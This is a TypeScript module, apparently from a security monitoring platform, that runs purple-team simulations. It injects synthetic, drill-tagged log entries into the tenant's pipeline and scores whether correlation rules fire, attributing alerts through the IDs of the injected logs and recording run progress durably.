export async function getSimulationRun(id: string): Promise<SimulationRun | undefined> {
  // The owning worker's Map has the freshest per-scenario progress; every other
  // worker resolves the durable row. Both paths return the same shape.
  const local = simulationRuns.get(id);
  if (local) return local;
  try {
    const [row] = await db.select().from(purpleTeamRuns).where(eq(purpleTeamRuns.id, id)).limit(1);
    return row ? rowToRun(row) : undefined;
  } catch {
    return undefined; // degraded mode — behaves like the old memory-only store
  }
}

export async function getRecentRuns(tenantId: string, limit = 20): Promise<SimulationRun[]> {
  const localRuns = [...simulationRuns.values()].filter((r) => r.tenantId === tenantId);
  try {
    const rows = await db.select().from(purpleTeamRuns)
      .where(eq(purpleTeamRuns.tenantId, tenantId))
      .orderBy(desc(purpleTeamRuns.startedAt))
      .limit(limit);
    const seen = new Set(rows.map((r: PurpleTeamRunRow) => r.id));
    // Prefer the local live object for a run this worker owns; also fold in any
    // local run whose durable insert failed (degraded mode) so it stays visible.
    const merged = rows.map((row: PurpleTeamRunRow) => simulationRuns.get(row.id) ?? rowToRun(row));
    for (const run of localRuns) if (!seen.has(run.id)) merged.push(run);
    return merged
      .sort((a: SimulationRun, b: SimulationRun) => b.startedAt.getTime() - a.startedAt.getTime())
      .slice(0, limit);
  } catch {
    // Most recent first (degraded, per-worker view)
    return localRuns
      .sort((a, b) => b.startedAt.getTime() - a.startedAt.getTime())
      .slice(0, limit);
  }
}

// Total number of runs for a tenant, ignoring any page limit. The list endpoint
// reports this as `total` so a client can detect that more runs exist beyond the
// returned (capped) page — getRecentRuns already slices to `limit`, so counting
// its result would cap `total` at the page size and hide the rest.
export async function countRuns(tenantId: string): Promise<number> {
  try {
    const [row] = await db.select({ n: count() }).from(purpleTeamRuns)
      .where(eq(purpleTeamRuns.tenantId, tenantId));
    return Number(row?.n ?? 0);
  } catch {
    let n = 0;
    for (const run of simulationRuns.values()) {
      if (run.tenantId === tenantId) n++;
    }
    return n;
  }
}

// ── Core simulation logic ──────────────────────────────────────────────────────

/**
 * Run a purple-team simulation for the given tenant.
 *
 * For each scenario:
 *   1. Build BatchLogEntry objects from logTemplates and inject them via batchLogWriter.
 *   2. Wait for the pipeline to process (default 2s, configurable via delayMs).
 *   3. Query the alerts table for any alert created within +5s of the injection timestamp
 *      whose title or description matches at least one expectedRulePattern.
 *   4. Score the scenario and build a ScenarioResult.
 *
 * dryRun=true skips actual log injection but still builds the result structure
 * with zero detections (useful for validating scenario configs).
 */
// Tenants with a simulation currently running. A run is a long-lived background
// loop (up to ~14 min with scenarioIds:"all" + delayMs:30000) that re-injects
// telemetry and issues alert-scan queries; without this, one user could launch many
// overlapping runs and accumulate unbounded background load / telemetry injection.
const activeRunsByTenant = new Set<string>();

/** Whether a purple-team simulation is currently running for a tenant. */
export function isSimulationRunning(tenantId: string): boolean {
  return activeRunsByTenant.has(tenantId);
}

/**
 * Cluster-wide variant of isSimulationRunning: the per-worker Set above cannot
 * see a run another worker owns, so with N workers a tenant could launch N
 * overlapping simulations. This also consults the durable store (bounded by
 * RUN_STALE_MS so a crashed worker's orphaned `running` row can't wedge the
 * tenant forever). DB failure degrades to the local answer, never to a refusal.
 */
export async function hasActiveSimulation(tenantId: string): Promise<boolean> {
  if (activeRunsByTenant.has(tenantId)) return true;
  try {
    const cutoff = new Date(Date.now() - RUN_STALE_MS);
    const [row] = await db.select({ n: count() }).from(purpleTeamRuns)
      .where(and(
        eq(purpleTeamRuns.tenantId, tenantId),
        eq(purpleTeamRuns.status, "running"),
        gte(purpleTeamRuns.startedAt, cutoff),
      ));
    return Number(row?.n ?? 0) > 0;
  } catch {
    return false;
  }
}

export async function runSimulation(
  tenantId: string,
  scenarioIds: string[],
  // B41 P3-01: the ROUTE may pre-allocate runId so its 202 Accepted can carry
  // the identifier the client needs to poll /api/purple-team/runs/:id — the
  // id used to exist only inside this promise, resolving after the client had
  // already received a 202 with no way to follow the run.
  options: { dryRun?: boolean; delayMs?: number; runId?: string } = {}
): Promise<SimulationRun> {
  const { dryRun = false, delayMs = 2000 } = options;

  const resolvedScenarios = scenarioIds
    .map((id) => getScenarioById(id))
    .filter((s): s is PurpleTeamScenario => s !== undefined);

  if (resolvedScenarios.length === 0) {
    throw new Error("No valid scenarios found for the provided IDs");
  }

  // One in-flight simulation per tenant — reject overlapping launches.
  if (activeRunsByTenant.has(tenantId)) {
    throw Object.assign(new Error("A purple-team simulation is already running for this tenant; wait for it to finish"),
      { code: "PURPLE_TEAM_RUN_IN_PROGRESS" });
  }
  activeRunsByTenant.add(tenantId);

  pruneRunStore();

  const runId = options.runId ?? randomUUID();
  const run: SimulationRun = {
    id: runId,
    tenantId,
    scenarioIds: resolvedScenarios.map((s) => s.id),
    status: "running",
    startedAt: new Date(),
    results: [],
    overallCoverageScore: 0,
    totalScenariosRun: resolvedScenarios.length,
    logsInjected: 0,
    detectedCount: 0,
    missedCount: 0,
    partialCount: 0,
  };
  simulationRuns.set(runId, run);
  // Checkpoint `running` durably. When the route pre-inserted the row (so its
  // 202 was pollable from any worker) this upsert fills in the resolved
  // scenario list; for direct callers (detection validation) it creates it.
  await persistRun(run);

  log.info("Purple team simulation started", {
    runId,
    tenantId,
    scenarioCount: resolvedScenarios.length,
    dryRun,
  });

  try {
    for (const scenario of resolvedScenarios) {
      const result = await runSingleScenario(tenantId, scenario, runId, dryRun, delayMs);
      run.results.push(result);
      run.logsInjected += result.logsInjected;

      if (result.detected) run.detectedCount++;
      else if (result.partial) run.partialCount++;
      else run.missedCount++;

      // Progress checkpoint so a poll served by ANOTHER worker sees per-scenario
      // results as they land, not just start/end states. One small UPDATE per
      // scenario (runs are ≤ a few dozen scenarios) — negligible next to the
      // multi-second injection delay each scenario already takes.
      await persistRun(run);
    }

    // Overall coverage: (detected×100 + partial×50) / (total×100) × 100
    const maxPts = run.totalScenariosRun * 100;
    const earned = run.detectedCount * 100 + run.partialCount * 50;
    run.overallCoverageScore = maxPts > 0 ? Math.round((earned / maxPts) * 100) : 0;

    run.status = "complete";
    run.completedAt = new Date();

    log.info("Purple team simulation complete", {
      runId,
      tenantId,
      coverage: run.overallCoverageScore,
      logsInjected: run.logsInjected,
      detected: run.detectedCount,
      partial: run.partialCount,
      missed: run.missedCount,
    });
  } catch (err: any) {
    run.status = "failed";
    run.completedAt = new Date();
    // Safe metadata only — message, never the stack — since the run row is
    // returned verbatim by the polling API.
    run.error = String(err?.message ?? err ?? "Simulation failed");
    log.error(`Purple team simulation failed (runId=${runId}, tenant=${tenantId}): ${err.message ?? String(err)}`, { stack: err.stack });
  } finally {
    activeRunsByTenant.delete(tenantId);
  }

  simulationRuns.set(runId, run);
  // Terminal checkpoint: completion or failure must be visible cluster-wide,
  // and it is what releases the durable one-run-per-tenant gate.
  await persistRun(run);
  void pruneDurableRuns(tenantId);
  return run;
}

/**
 * The security_logs row a scenario template becomes — shaped as REAL INGESTION
 * would shape the same line, so the correlation engine evaluates a drill on the
 * data it would have in production.
 *
 * These templates are genuine vendor log lines, and every one of them carries
 * the fields detection keys on. The first version injected them as bare
 * `message` text: every row had NULL source_ip and NULL user, and every
 * brute-force / spray / scan rule — THRESHOLD rules grouped per source or per
 * account — could never reach a threshold, so the simulator reported "not
 * detected" for detections that work (fixed by running the parser, c0f99006).
 *
 * The second version adopted only sourceIp/destinationIp/user/action from the
 * parse and stopped there. That left the same defect for every other key the
 * engine's resolver reads: `host` resolves from rawPayload.hostname or
 * normalizedPayload host.name, `process_name` from process.name, `object_name`
 * from file.path — and none of those existed on a drill row, so
 * resolveGroupKey() was "" and fireIfThresholdMet FAILED CLOSED (correctly)
 * for the 12 host-grouped and 3 process-grouped rules in the library. The
 * ransomware scenario's own volume rule, "Ransomware File Extension Mass
 * Rename" (threshold 20, groupBy host), was among them. Real ingestion of the
 * same line keeps the raw text, carries hostname/application in rawPayload
 * (routes.ts processIngestedLogs), stores port/protocol/iocs, and builds the
 * ECS tree with normalizeParsedLine (logGate) — so this does the same.
 *
 * Attribution is preserved deliberately: `source` stays
 * "purple-team-simulator", `category` stays the scenario's declared one, and
 * rawPayload keeps the run/scenario markers, so a run remains attributable,
 * scenario-scoped, and identifiable as a drill downstream (no paging, no SOAR).
 * `message` stays the template rather than the parser's summary so a rule that
 * reads the line's own tokens sees them; the raw line is ALSO kept, as ingest
 * does, because that is the surface positive message rules search.
 */
export function buildInjectedEntry(args: {
  id: string;
  tenantId: string;
  timestamp: Date;
  runId: string;
  scenario: PurpleTeamScenario;
  template: string;
}): BatchLogEntry {
  const { id, tenantId, timestamp, runId, scenario, template } = args;
  let parsed: any = null;
  try { parsed = parseLogLine(template); } catch { parsed = null; }
  let normalizedPayload: Record<string, unknown> | undefined;
  try {
    normalizedPayload = parsed
      ? (normalizeParsedLine(parsed, undefined, template) as Record<string, unknown> | undefined)
      : undefined;
  } catch { normalizedPayload = undefined; }
  return {
    id,
    tenantId,
    timestamp,
    source: "purple-team-simulator",
    level: severityToLevel(scenario.difficulty) as "error" | "warn" | "info" | "debug",
    category: scenario.category,
    message: template,
    sourceIp: parsed?.sourceIp ?? null,
    destinationIp: parsed?.destinationIp ?? null,
    user: parsed?.user ?? null,
    action: parsed?.action ?? null,
    port: parsed?.port ?? null,
    protocol: parsed?.protocol ?? null,
    iocs: parsed?.iocs ?? null,
    rawPayload: {
      purpleTeamRunId: runId,
      scenarioId: scenario.id,
      mitreId: scenario.mitreId,
      tacticId: scenario.tacticId,
      simulatedAttack: true,
      parserUsed: "purple-team",
      // Which real parser claimed the line, so a scenario that stops being
      // parsed (a renamed vendor format, a tightened gate) is diagnosable
      // rather than silently becoming undetectable again.
      templateParser: parsed?.parserUsed ?? null,
      rawTemplate: template,
      // What ingestion keeps: the original line, and the two parser fields that
      // have no first-class column (routes.ts carries them the same way).
      raw: template,
      hostname: parsed?.hostname ?? null,
      application: parsed?.application ?? null,
    },
    normalizedPayload,
    sourceAgentType: "direct_api" as const,
  };
}

async function runSingleScenario(
  tenantId: string,
  scenario: PurpleTeamScenario,
  runId: string,
  dryRun: boolean,
  delayMs: number
): Promise<ScenarioResult> {
  const injectedAt = new Date();
  let logsInjected = 0;

  // Pre-minted IDs for the logs THIS scenario injects. batchLogWriter honors a
  // caller-supplied entry.id and threads it through as the persisted
  // security_logs row id, which the correlation engine copies into
  // alerts.source_log_ids (createAlertFromRule). That is what lets us attribute
  // a fired alert to THIS scenario precisely (sourceLogIds ∩ injectedLogIds)
  // instead of guessing from a raw time window over all tenant traffic.
  const injectedLogIds = new Set<string>();

  if (!dryRun) {
    // Inject each log template as a real log entry into the pipeline. The row
    // is shaped by buildInjectedEntry — the same shape ingestion gives the line.
    const entries = scenario.logTemplates.map((template) => {
      const id = randomUUID();
      injectedLogIds.add(id);
      return buildInjectedEntry({ id, tenantId, timestamp: injectedAt, runId, scenario, template });
    });

    const { accepted, dropped } = batchLogWriter.enqueueMany(entries);
    logsInjected = accepted;
    if (dropped > 0) {
      log.warn("Purple team log injection partially dropped", {
        runId,
        scenarioId: scenario.id,
        accepted,
        dropped,
      });
    }

    // Wait for the pipeline to process and correlation rules to fire
    await sleep(delayMs);
  }

  // Query for alerts created within 5 seconds of injection that match expected patterns
  const windowEnd = new Date(injectedAt.getTime() + 5000 + delayMs);

  let firedAlerts: Array<{
    id: string;
    title: string;
    description: string | null;
    severity: string;
    correlationRuleId: string | null;
    sourceLogIds: string[] | null;
  }> = [];

  if (!dryRun) {
    try {
      firedAlerts = await db
        .select({
          id: alerts.id,
          title: alerts.title,
          description: alerts.description,
          severity: alerts.severity,
          correlationRuleId: alerts.correlationRuleId,
          sourceLogIds: alerts.sourceLogIds,
        })
        .from(alerts)
        .where(
          and(
            eq(alerts.tenantId, tenantId),
            gte(alerts.createdAt, injectedAt),
            lte(alerts.createdAt, windowEnd),
          )
        )
        // B42-P3-04: the fetch was an UNORDERED limit(50) — under real tenant
        // load, scenario-generated alerts could fall outside the arbitrary 50
        // rows and the scenario scored "missed" while its alert existed.
        // Ascending from the injection instant puts the scenario's own alerts
        // (which fire right after injection) first, and the bound is high
        // enough that a busy tenant's unrelated alerts can't crowd them out.
        .orderBy(alerts.createdAt)
        .limit(500);
    } catch (err: any) {
      log.warn("Alert query failed during scoring", {
        runId,
        scenarioId: scenario.id,
        error: err.message,
      });
    }
  }

  // Attribute fired alerts to THIS scenario by EVIDENCE: an alert counts only
  // when one of the logs this scenario injected is in its source_log_ids. Both
  // "detected" and "partial" must be based on alerts attributable to THIS
  // scenario, not on any tenant traffic in the window — firedAlerts is every
  // tenant alert in the ~7s window, so on a live tenant with background traffic a
  // real alert whose title merely contains a generic token ("powershell", "rdp",
  // "ntlm", "sudo") would mark a genuinely-missed scenario as detected (100 pts),
  // inflating coverage — the exact failure a detection-validation tool must not
  // have. source_log_ids is populated by the correlation engine
  // (createAlertFromRule); mitreTechniqueIds is NOT, so it cannot be the key.
  const scenarioAlerts = firedAlerts.filter((a) =>
    (a.sourceLogIds ?? []).some((id) => injectedLogIds.has(id)),
  );

  // Among the alerts attributable to this scenario, did the RIGHT detection fire?
  //   detected (100) → an attributable alert matches an expected rule pattern
  //   partial  (50)  → an attributable alert fired but matched no expected pattern
  //   missed   (0)   → nothing attributable fired
  const matchedAlerts = scenarioAlerts.filter((alert) =>
    matchesAnyPattern(
      `${alert.title} ${alert.description ?? ""}`.toLowerCase(),
      scenario.expectedRulePatterns,
    ),
  );

  const missedPatterns = scenario.expectedRulePatterns.filter((pattern) =>
    !scenarioAlerts.some((alert) =>
      `${alert.title} ${alert.description ?? ""}`.toLowerCase().includes(pattern.toLowerCase()),
    ),
  );

  const matchedRuleIds = matchedAlerts
    .map((a) => a.correlationRuleId)
    .filter((id): id is string => id !== null);

  const detected = matchedAlerts.length > 0;
  const partial = !detected && scenarioAlerts.length > 0;
  const coverageScore = detected ? 100 : partial ? 50 : 0;

  const recommendation = buildRecommendation(scenario, detected, partial, missedPatterns);

  return {
    scenarioId: scenario.id,
    scenarioName: scenario.name,
    mitreId: scenario.mitreId,
    detected,
    partial,
    alertsFired: scenarioAlerts.length,
    logsInjected,
    matchedRuleIds,
    missedPatterns,
    coverageScore,
    recommendation,
  };
}

// ── Helper functions ───────────────────────────────────────────────────────────

function matchesAnyPattern(text: string, patterns: string[]): boolean {
  return patterns.some((p) => text.includes(p.toLowerCase()));
}

function severityToLevel(difficulty: PurpleTeamScenario["difficulty"]): string {
  switch (difficulty) {
    case "critical": return "error";
    case "high":     return "warn";
    case "medium":   return "info";
    default:         return "info";
  }
}

function buildRecommendation(
  scenario: PurpleTeamScenario,
  detected: boolean,
  partial: boolean,
  missedPatterns: string[]
): string {
  if (detected) {
    return `Coverage confirmed for ${scenario.mitreId} (${scenario.name}). Review alert fidelity and tune false-positive rate.`;
  }
  if (partial) {
    return `Partial coverage for ${scenario.mitreId}. Alert fired but did not match expected detection patterns. Review rule conditions for: ${missedPatterns.join(", ")}.`;
  }
  return (
    `No detection for ${scenario.mitreId} (${scenario.name}). ` +
    `Create or update correlation rules targeting patterns: ${missedPatterns.join(", ")}. ` +
    `Consider enabling detection for MITRE tactic ${scenario.tacticId} (${scenario.tacticName}).`
  );
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}
